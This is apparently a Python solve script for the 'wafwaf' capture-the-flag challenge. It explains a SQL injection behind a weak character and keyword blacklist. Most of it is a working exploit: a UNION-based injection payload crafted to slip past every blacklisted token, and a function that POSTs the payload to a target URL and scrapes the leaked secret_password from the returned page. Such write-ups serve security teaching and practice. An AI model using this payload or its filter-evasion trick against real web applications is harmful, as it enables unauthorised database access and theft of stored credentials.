#!/usr/bin/env python3
"""Exploit for wafwaf (Google CTF 2019 Beginners Quest).

Vulnerability: main.py builds SQL by string interpolation
    select name, population from users where name = "%s";
with only a weak blacklist (FORBIDDEN_CHARS = # < > = % - ;
FORBIDDEN_WORDS = or is like join 0 limit char) and name.lower().

A UNION injection that avoids every blacklisted token leaks
users.secret_password (the flag) through the rendered "population" slot.

Usage:  python solve.py http://host:port/
"""
import sys, re, urllib.request, urllib.parse

# Avoids #,<,>,=,%,- and the words or/is/like/join/0/limit/char.
# Aliases the users row as (a,b,c,d) and returns name(b), secret_password(d)
# for id(a) between 1 and 1.
PAYLOAD = ('1" union select b,d from (SELECT 1 as a, 2 as b, 3 as c, 4 as d '
           'where false union select * from users) where a between 1 and 1 /*')

def exploit(base):
    data = urllib.parse.urlencode({"name": PAYLOAD}).encode()
    html = urllib.request.urlopen(base, data=data, timeout=10).read().decode("utf-8","replace")
    m = re.search(r"currently <em>.*?</em> (.*?) in your area", html)
    return m.group(1) if m else None

if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000/"
    secret = exploit(base)
    print("leaked secret_password:", secret)
